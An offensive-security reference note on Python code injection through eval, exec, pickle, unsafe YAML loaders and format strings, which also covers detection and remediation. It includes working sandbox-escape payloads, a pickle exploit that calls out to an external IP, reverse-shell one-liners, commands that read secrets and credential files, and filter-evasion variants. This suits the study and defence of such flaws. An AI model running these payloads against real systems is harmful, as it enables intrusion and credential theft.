# Python-Code-Injection

Python code injection is the flaw where request data reaches a construct that compiles or evaluates Python at runtime — `eval`, `exec`, `pickle.loads`, an unsafe YAML loader, or a format string resolved against attacker-influenced objects — handing the attacker the interpreter that serves the request.

> [!warning] Authorised use only
> Every payload here executes in the Python process that receives it, with the privileges of the service account. Deserialization payloads execute *during parsing*, before any application logic sees them, so there is no "safe" way to send one at a system you are not authorised to test. Run these only against a lab you built or a target you have explicit written authorisation for.

---

## Overview

Python is the language whose code-injection surface is least obvious, because most of it does not look like an evaluation sink. `eval` and `exec` are the honest ones. The dangerous ones are the parsers: `pickle.loads` executes code by design, `yaml.load` with the wrong loader constructs arbitrary objects, and `str.format` walks attribute chains on whatever you hand it. An application can be fully compromised without a single `eval` in the codebase.

The sink families, and what each actually gives an attacker:

| Sink | Reached by | Result |
| --- | --- | --- |
| `eval(expr)` | A single expression | Arbitrary expression evaluation, which reaches `__import__` |
| `exec(src)` | A statement block | Arbitrary Python, including imports, definitions, and assignment |
| `pickle.loads` / `shelve` / `dill` / `joblib` | Any deserialized blob — a cookie, a cache entry, a session, a model file | Arbitrary code during *unpickling* |
| `yaml.load` without a safe loader | Any YAML the application parses | Arbitrary object construction, and therefore code |
| `str.format` / `Template` against attacker input | A user-controlled *format string* | Attribute traversal into `__globals__`; config and secret disclosure |
| `subprocess(..., shell=True)` / `os.system` | A command string | Shell injection, not Python evaluation, but the usual escalation target |
| Jinja2 template compilation | A user-controlled *template* | Server-side template injection, which reaches the same interpreter |
| `input()` on Python 2 | Any prompt | Evaluated the typed text; a Python 2-only footgun, gone in Python 3 |

Two of these deserve emphasis because the documentation is unambiguous and a report can quote it directly.

> [!important] Python's own documentation forbids both patterns
> `eval` and `exec` both carry: *"Warning: This function executes arbitrary code. Calling it with untrusted user-supplied input will lead to security vulnerabilities."* The docs also close the most common misconception about hardening them: *"Overriding `__builtins__` can be used to restrict or change the available names, but this is **not** a security mechanism: the executed code can still access all builtins."*
>
> The `pickle` module opens with: *"The `pickle` module **is not secure**. Only unpickle data you trust. It is possible to construct malicious pickle data which will **execute arbitrary code during unpickling**. Never unpickle data that could have come from an untrusted source, or that could have been tampered with."*

The code-review view of the same sink set — finding these in a repository rather than reaching them over HTTP — is [[Python-Sink-Taxonomy]]. This note is the black-box counterpart and does not restate it.

---

## How it works

### The evaluation sink

A minimal vulnerable handler:

```python
from flask import Flask, request, jsonify

app = Flask(__name__)

@app.route("/api/calc", methods=["POST"])
def calc():
    expression = request.json["expression"]
    return jsonify(result=eval(expression))       # request data becomes code
```

```http
POST /api/calc HTTP/1.1
Host: target.example.com
Content-Type: application/json
Content-Length: 24

{"expression":"7*7"}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 17

{"result":49}
```

`eval` takes an expression, so a payload must *be* one. Where the sink is `exec`, statements and imports work directly and newlines are available.

### Why an empty `__builtins__` is not a sandbox

The most common attempted hardening is `eval(expr, {"__builtins__": {}})`, which removes the obvious names. It does not work, and Python's documentation says so explicitly. Every Python object has a type; every type has `__base__`; `object.__subclasses__()` enumerates every class loaded in the process; and some of those classes carry a `__globals__` dictionary that still contains a working `__builtins__`.

Verified on **Python 3.13.14** — the payload below runs with builtins stripped:

```python
[c for c in ().__class__.__base__.__subclasses__()
   if c.__name__ == 'ModuleSpec'][0] \
   .__init__.__globals__['__builtins__']['__import__']('os') \
   .popen('id').read()
```

```bash
python3 - <<'EOF'
payload = ("[c for c in ().__class__.__base__.__subclasses__() "
           "if c.__name__ == 'ModuleSpec'][0]"
           ".__init__.__globals__['__builtins__']['__import__']('os')"
           ".popen('id').read()")
print(eval(payload, {'__builtins__': {}}).strip())
EOF
```

```text
uid=1002(labuser) gid=1002(labuser) groups=1002(labuser),...
```

> [!note] Index-based subclass payloads are version-fragile
> Older write-ups use a fixed index — `().__class__.__base__.__subclasses__()[133]` — chosen for whichever Python version the author had. The subclass list length and ordering change between releases and even between applications, because it reflects every class the process has imported. On this host `object.__subclasses__()` returned 170 entries and `ModuleSpec` sat at index 121; `Popen` was **not** present at all. **Select by `__name__`, not by index**, and be prepared for the target's list to differ from your lab's.

The same escape restated as a general recipe, useful when `ModuleSpec` is not loaded:

```python
# Enumerate candidates first, then pick one that is actually present
[c.__name__ for c in ().__class__.__base__.__subclasses__()
   if getattr(getattr(c, '__init__', None), '__globals__', None)
   and '__builtins__' in c.__init__.__globals__][:10]
```

Because the enumeration itself needs `getattr`, run it against a sink that has builtins available, or fall back to the name-matching list comprehension above, which uses none.

### Deserialization as an evaluation sink

`pickle` invokes `__reduce__` on the object being restored, which is a `(callable, args)` pair the pickle stream itself specifies. Building one is four lines. Verified on Python 3.13.14:

```python
import pickle, os

class Exploit:
    def __reduce__(self):
        return (os.system, ("echo pickle-rce-ok",))

payload = pickle.dumps(Exploit())     # 56 bytes on this host
pickle.loads(payload)                 # prints: pickle-rce-ok
```

Anywhere an application unpickles data it did not itself produce and integrity-protect — a session cookie, a cache entry, a message-queue body, a downloaded machine-learning model — that is remote code execution. `dill`, `joblib`, `shelve`, and `torch.load` in its default mode all sit on the same primitive. See [[Insecure-Deserialization]] and [[Insecure-Deserialization-Chains]].

### YAML loaders

PyYAML's loader choice is the whole control. Verified on PyYAML 6.0.3:

```python
import yaml

yaml.safe_load("a: 1")                                    # {'a': 1} — safe
yaml.load(doc, Loader=yaml.FullLoader)                    # raises ConstructorError on python/object/apply
yaml.load(doc, Loader=yaml.UnsafeLoader)                  # executes
```

```yaml
!!python/object/apply:os.system ['echo yaml-unsafe']
```

`FullLoader` raised a `ConstructorError` for that document on this host; `UnsafeLoader` executed it. `yaml.load()` called with no `Loader` argument is the historically dangerous form and is what you are hoping to find. Always report the loader by name.

### Format-string attribute traversal

`str.format` resolves attribute and index expressions inside the format string. If the *format string* is attacker-controlled — a user-editable notification template, a customisable log format, a report header — the attacker can walk from any argument into the module's globals. Verified on Python 3.13.14:

```python
CFG = {'SECRET': 's3cr3t'}

class App:
    def __init__(self): pass
    config = CFG

"{0.__init__.__globals__[CFG][SECRET]}".format(App())   # -> 's3cr3t'
```

This is disclosure rather than execution — `format` will not call anything — but it reaches configuration, secret keys, and connection strings, which is usually enough. Note the traversal needs a *user-defined* `__init__`: a built-in class's `__init__` is a `method-wrapper` with no `__globals__`, which is why the naive `{0.__class__.__init__.__globals__}` payload fails on many objects.

f-strings are **not** a sink for this: they are compiled at parse time from source, so a runtime string can never become one. `str.format`, `string.Template.substitute`, and `%`-formatting against user-controlled format strings are.

### Where Jinja2 fits

If the user controls the *data* rendered into a template, that is at most an output-encoding problem. If the user controls the *template source*, Jinja2 compiles it to Python and you are in the same interpreter — the classic `{{ ''.__class__.__mro__[1].__subclasses__() }}` chain is the same subclass walk shown above, wearing template syntax. That belongs to [[Server-Side-Template-Injection(SSTI)]], with the discriminating probes in [[Detecting-SSTI]].

---

## Finding it

### Arithmetic differential

Distinguish evaluation from reflection with an expression whose value differs from its text:

```bash
curl -sS -X POST http://target.example.com:5000/api/calc \
  -H 'Content-Type: application/json' \
  -d '{"expression":"7*7"}'
```

```json
{"result":49}
```

For a parameter concatenated into a larger expression, break out of the string first:

```text
'+str(7*7)+'
"+str(7*7)+"
'; print(7*7) #
1 if 7*7 else 0
```

The trailing `#` is Python's comment character and neutralises whatever the application appended.

### Timing oracle for blind sinks

```python
__import__('time').sleep(10)
```

```bash
for d in 0 3 6; do
  printf '%2ss -> ' "$d"
  curl -s -o /dev/null -w '%{time_total}\n' \
    -X POST http://target.example.com:5000/api/calc \
    -H 'Content-Type: application/json' \
    -d "{\"expression\":\"__import__('time').sleep($d)\"}"
done
```

```text
 0s -> 0.012
 3s -> 3.016
 6s -> 6.021
```

Unlike Node, a `sleep()` in a threaded WSGI worker blocks only that worker rather than the whole service — but a synchronous framework with a small worker pool will still degrade under repeated probes. Keep the delays short and the repetitions few. In an `asyncio` application, a blocking `time.sleep` *does* stall the event loop, exactly as in [[Server-Side-JavaScript-Injection]].

### Out-of-band probe

Preferable where the response is discarded, and it works through most output filtering:

```python
__import__('socket').gethostbyname('probe-a1b2c3.<your-collaborator-domain>')
```

```python
__import__('urllib.request', fromlist=['x']).urlopen('http://<collab>/p?h=' + __import__('socket').gethostname())
```

DNS usually escapes egress filters that block outbound HTTP; try it first. See [[Burp-Collaborator]] for receiving the callback and [[Blind-Command-Injection-Payloads]] for the shell-side equivalents.

### Fingerprinting the runtime

Read-only expressions that establish where you are without changing anything:

```python
__import__('sys').version
__import__('sys').executable
__import__('os').getcwd()
__import__('os').getuid()
len(__import__('os').environ)          # count before dumping
__import__('socket').gethostname()
len(().__class__.__base__.__subclasses__())
```

Count environment variables before printing them. In a containerised deployment `os.environ` routinely carries database URLs, cloud credentials, and signing keys — pulling all of it into a report is a data-handling decision.

---

## Exploitation

> [!warning] Escalate only as far as the engagement requires
> `sys.version` and a directory listing prove the vulnerability. A reverse shell adds no evidence and creates a live connection you must then account for and close. Agree the escalation depth in advance.

### Command execution

```python
__import__('os').popen('id').read()
```

```python
__import__('subprocess').check_output(['id']).decode()
```

```python
__import__('os').system('id')          # returns an exit status, prints to the server's stdout
```

Prefer `popen().read()` or `check_output()` over `system()`: `system` returns only an exit code and sends the output to the server's own stdout, where you cannot see it.

With builtins stripped, chain through the subclass walk instead:

```python
[c for c in ().__class__.__base__.__subclasses__() if c.__name__=='ModuleSpec'][0].__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()
```

### File read and write

```python
open('/etc/passwd').read()
```

```python
__import__('os').listdir('.')
```

```python
open(__import__('os').getcwd() + '/.env').read()
```

```python
open('settings.py').read()
```

A Django `settings.py` or a Flask `config.py` typically contains `SECRET_KEY` and the database connection string. In Django, the `SECRET_KEY` alone is enough to forge signed cookies and session data.

### Credential and configuration disclosure

```python
dict(__import__('os').environ)
```

```python
# Narrower, and better practice: name what you are looking for
{k: v for k, v in __import__('os').environ.items()
   if any(t in k.upper() for t in ('SECRET','TOKEN','KEY','PASS','DSN','URL'))}
```

```python
__import__('sys').modules['__main__'].__dict__.keys()
```

The last one enumerates the running application's own globals, which frequently include the database session, the configuration object, and the framework's app instance — a shortcut to everything without touching the filesystem.

### Reverse shell

Only with explicit authorisation, and only after agreeing cleanup:

```python
__import__('os').system("bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'")
```

```python
# Pure Python, for a host with no bash
exec("""
import socket,subprocess,os,pty
s=socket.socket(); s.connect(("10.10.14.5",4444))
os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)
pty.spawn("/bin/sh")
""")
```

The second form requires an `exec` sink rather than `eval`, because it is a statement block. Stabilising the resulting session is covered in Remote-Code-Execution-to-Reverse-shell.

### Deserialization payload

Where the sink is `pickle.loads` on request-controlled data — a session cookie, a cache key, an uploaded model — the payload is built locally and sent as bytes:

```bash
python3 - <<'EOF'
import pickle, os, base64
class Exploit:
    def __reduce__(self):
        return (os.system, ("curl http://10.10.14.5/p?h=$(hostname)",))
print(base64.b64encode(pickle.dumps(Exploit())).decode())
EOF
```

```text
gASVSAAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjC...
```

Send that Base64 blob wherever the application accepts the serialized value. Note that `ysoserial` is **not installed** on this machine and is a Java tool in any case; for Python the four lines above are the whole toolchain. See [[Insecure-Deserialization]].

### Filter evasion

Blacklists on a Python evaluation sink fail the same way they fail everywhere else — the identifier is constructible at runtime:

```python
# getattr avoids the literal attribute name
getattr(__import__('os'), 'pop'+'en')('id').read()
```

```python
# The import name assembled from fragments
__import__('o'+'s').popen('id').read()
```

```python
# Via the builtins module rather than the __import__ builtin
__builtins__.__dict__['__imp'+'ort__']('os').popen('id').read()
```

```python
# Character codes, when alphabetic tokens are filtered
__import__(''.join([chr(111),chr(115)])).popen('id').read()
```

```python
# Base64, when the payload alphabet is restricted
eval(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5wb3BlbignaWQnKS5yZWFkKCk=').decode())
```

```python
# Reversed strings, against naive substring rules
__import__('so'[::-1]).popen('di'[::-1]).read()
```

Only the last of these needs no parenthesised call chain a filter might count. The shell-side equivalents are in [[Command-Injection-Filter-Bypass]].

---

## Impact

| Dimension | Effect |
| --- | --- |
| Confidentiality | Complete. `os.environ`, `settings.py`, `.env`, application source, and any file the service account can read. A leaked Django `SECRET_KEY` extends this to forging any signed value the application issues. |
| Integrity | Complete. Arbitrary file write and arbitrary writes through the application's own ORM session. |
| Availability | High. `sys.exit()`, a fork bomb, or a blocking sleep against a small worker pool. In an `asyncio` application a single synchronous payload stalls the whole event loop. |
| Persistence | A write into the application directory survives the request; a modified `.pth` file or a poisoned cache entry survives a restart. |
| Lateral movement | The service's network position and any instance credentials in the environment — see [[SSRF-to-Cloud-Metadata]]. |
| Deserialization-specific | Executes **during parsing**, before authentication or authorisation logic runs, so an unauthenticated endpoint that unpickles is pre-auth RCE. |
| Typical severity | Critical. |
| CWE | [CWE-94](https://cwe.mitre.org/data/definitions/94.html), [CWE-95: Eval Injection](https://cwe.mitre.org/data/definitions/95.html), and [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html) for the pickle and YAML cases. |

---

## Detection

**In the codebase.** `semgrep` and `codeql` are **not installed** on this machine, so the greps below are the baseline; [[Static-Analysis-Rule-Authoring]] covers writing a proper rule where a scanner is available. Bandit is the standard Python-specific linter for this job and flags most of these families out of the box (`B102` `exec_used`, `B301` `pickle`, `B307` `eval`, `B506` `yaml_load`, `B602` `subprocess_popen_with_shell_equals_true`).

```bash
# Evaluation sinks
grep -rnE '\b(eval|exec|compile)\s*\(' --include='*.py' . | grep -v '/tests\?/'

# Deserialization
grep -rnE '\b(pickle|cPickle|dill|joblib|shelve)\b.*\b(load|loads)\s*\(' --include='*.py' .
grep -rnE 'torch\.load\s*\(' --include='*.py' .

# YAML loader choice — safe_load is fine, everything else needs review
grep -rnE 'yaml\.load\s*\(' --include='*.py' . | grep -v 'safe_load'
grep -rnE 'Loader\s*=\s*(yaml\.)?(Unsafe|Full|)Loader' --include='*.py' .

# Shell execution
grep -rnE 'os\.(system|popen)\s*\(|shell\s*=\s*True' --include='*.py' .

# Format strings built from variables rather than literals
grep -rnE '\.format\s*\(|%\s*\(|Template\s*\(' --include='*.py' .
```

The last grep over-reports heavily; the question for each hit is whether the *format string itself* comes from user input or from a literal in the source. Only the former is a sink. [[Source-to-Sink-Taint-Tracing]] is the method for answering it.

**At runtime.**

- **Log and alert on `SyntaxError`, `NameError`, and `ConstructorError` raised inside a request handler.** These are what an attacker generates while tuning a payload, and they arrive before the working one does. Ship them to your log pipeline and never render them to the response — a Flask or Django debug traceback is a complete disclosure of source, locals, and configuration. See [[Debug-and-Error-Leakage]].
- **Alert on process creation from the web tier.** An application server that never legitimately forks should treat any `os.popen` / `subprocess` as an incident. This survives every obfuscation above, because obfuscation changes the input, not the syscall.
- **Use `sys.setaudithook` / the audit-event system (PEP 578, Python 3.8+).** Python emits audit events including `exec`, `compile`, `import`, `pickle.find_class`, and `os.system`. An audit hook that logs or blocks `pickle.find_class` for unexpected modules is the single most effective runtime control against deserialization payloads, and it is built into the standard library.
- **Alert on unexpected egress**, which is how the out-of-band probes and reverse shells surface on the network.
- **File-integrity monitoring** on the application directory catches a written backdoor.

**In logs.** These payloads normally arrive by POST or in a JSON body, which a default access log does not record. If access-log grep is your only detection you will see the reconnaissance and none of the exploitation. Log bodies for the specific endpoints that accept expressions or serialized values, redacting or hashing values that may contain user data.

---

## Remediation

**Remove the sink.**

- Delete `eval` and `exec`. For parsing a literal value, `ast.literal_eval` evaluates only literals — strings, numbers, tuples, lists, dicts, sets, booleans, `None` — and raises on anything else. For arithmetic or filter expressions, use a purpose-built expression parser with its own grammar, or build a restricted evaluator over `ast.parse` that allowlists node types.
- **Do not attempt to sandbox `eval` with a restricted globals dict.** Python's own documentation states this is *not* a security mechanism, and the verified payload above defeats it.
- **Never unpickle untrusted data.** Use JSON for anything crossing a trust boundary. Where a binary format is genuinely required, sign it with `hmac` and verify before parsing — the pickle documentation recommends exactly this — and remember that verification must happen *before* `loads`, not after.
- **Use `yaml.safe_load` exclusively.** Never call `yaml.load` without a `Loader`, and never use `UnsafeLoader`. `FullLoader` blocked the `python/object/apply` payload in the test above but is still not the documented safe choice.
- **Never let a user supply a format string or a template source.** User-supplied *data* passed to a fixed format string is fine; a user-supplied *format string* is a traversal primitive.
- **Use `subprocess` with an argument list and `shell=False`** (the default). That removes the shell metacharacter problem entirely — this is the fix for [[OS-Command-Injection]] in Python.

The safe replacement for a "call the handler the user named" pattern:

```python
# Vulnerable: the user's string becomes code
result = eval(f"handlers.{request.json['action']}(payload)")

# Fixed: the user's string selects from a fixed map and is never evaluated
HANDLERS = {
    "refund":  handle_refund,
    "reissue": handle_reissue,
}
action = request.json.get("action")
if action not in HANDLERS:
    return jsonify(error="unknown action"), 400
result = HANDLERS[action](payload)
```

The `in` check against a plain `dict` is safe here because Python dictionaries do not inherit attacker-reachable keys the way a JavaScript object prototype does — the equivalent guard is only needed in [[Server-Side-JavaScript-Injection]].

**Defence in depth:**

```python
# Audit hook: refuse to unpickle anything outside an explicit module allowlist
import sys

ALLOWED = {"myapp.models", "datetime"}

def hook(event, args):
    if event == "pickle.find_class":
        module, name = args
        if module not in ALLOWED:
            raise RuntimeError(f"blocked unpickling of {module}.{name}")
    if event in ("exec", "compile"):
        raise RuntimeError(f"blocked dynamic code: {event}")

sys.addaudithook(hook)
```

- Run the application as an unprivileged user with a read-only application directory, so code execution cannot become a persistent backdoor.
- Apply an egress network policy; a service that cannot open arbitrary outbound connections cannot host a reverse shell or exfiltrate over DNS.
- Keep secrets out of `os.environ` where the platform offers a mounted secret file with restrictive permissions.
- Run Bandit in CI as a blocking check for the sink families above.
- Re-test the fix with the full evasion set, not only the payload from the report.

---

## References

- [Python documentation — `eval()`](https://docs.python.org/3/library/functions.html#eval) and [`exec()`](https://docs.python.org/3/library/functions.html#exec)
- [Python documentation — `pickle`](https://docs.python.org/3/library/pickle.html) ("The `pickle` module is not secure. Only unpickle data you trust.")
- [Python documentation — `ast.literal_eval()`](https://docs.python.org/3/library/ast.html#ast.literal_eval)
- [Python documentation — `sys.addaudithook()` and audit events](https://docs.python.org/3/library/sys.html#sys.addaudithook)
- [PEP 578 — Python Runtime Audit Hooks](https://peps.python.org/pep-0578/)
- [Python documentation — `subprocess` security considerations](https://docs.python.org/3/library/subprocess.html#security-considerations)
- [PyYAML documentation — loading YAML safely](https://pyyaml.org/wiki/PyYAMLDocumentation)
- [Bandit — Python security linter](https://bandit.readthedocs.io/)
- [OWASP — Code Injection](https://owasp.org/www-community/attacks/Code_Injection)
- [OWASP Cheat Sheet — Deserialization](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
- [CWE-95: Eval Injection](https://cwe.mitre.org/data/definitions/95.html)
- [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html)

---

## Related

- [[Code-Injection]] — the class overview and hub this note sits under.
- [[PHP-Code-Injection]] — the same flaw class in a PHP runtime, with a full lab series.
- [[Server-Side-JavaScript-Injection]] — the same flaw class in a Node.js runtime.
- [[Python-Sink-Taxonomy]] — the code-review view of every Python sink named here.
- [[Source-to-Sink-Taint-Tracing]] — proving that request data actually reaches the sink.
- [[Insecure-Deserialization]] — the pickle and YAML cases in their own right.
- [[Insecure-Deserialization-Chains]] — building a gadget chain once a deserialization sink is confirmed.
- [[Server-Side-Template-Injection(SSTI)]] — the Jinja2 boundary and the same subclass walk in template syntax.
- [[Detecting-SSTI]] — the probes that tell template injection and code injection apart.
- [[OS-Command-Injection]] — the `subprocess` escalation target and its own injection class.
- [[Command-Injection-Filter-Bypass]] — shell-side equivalents of the evasion shown here.
- Remote-Code-Execution-to-Reverse-shell — turning confirmed execution into an interactive session.
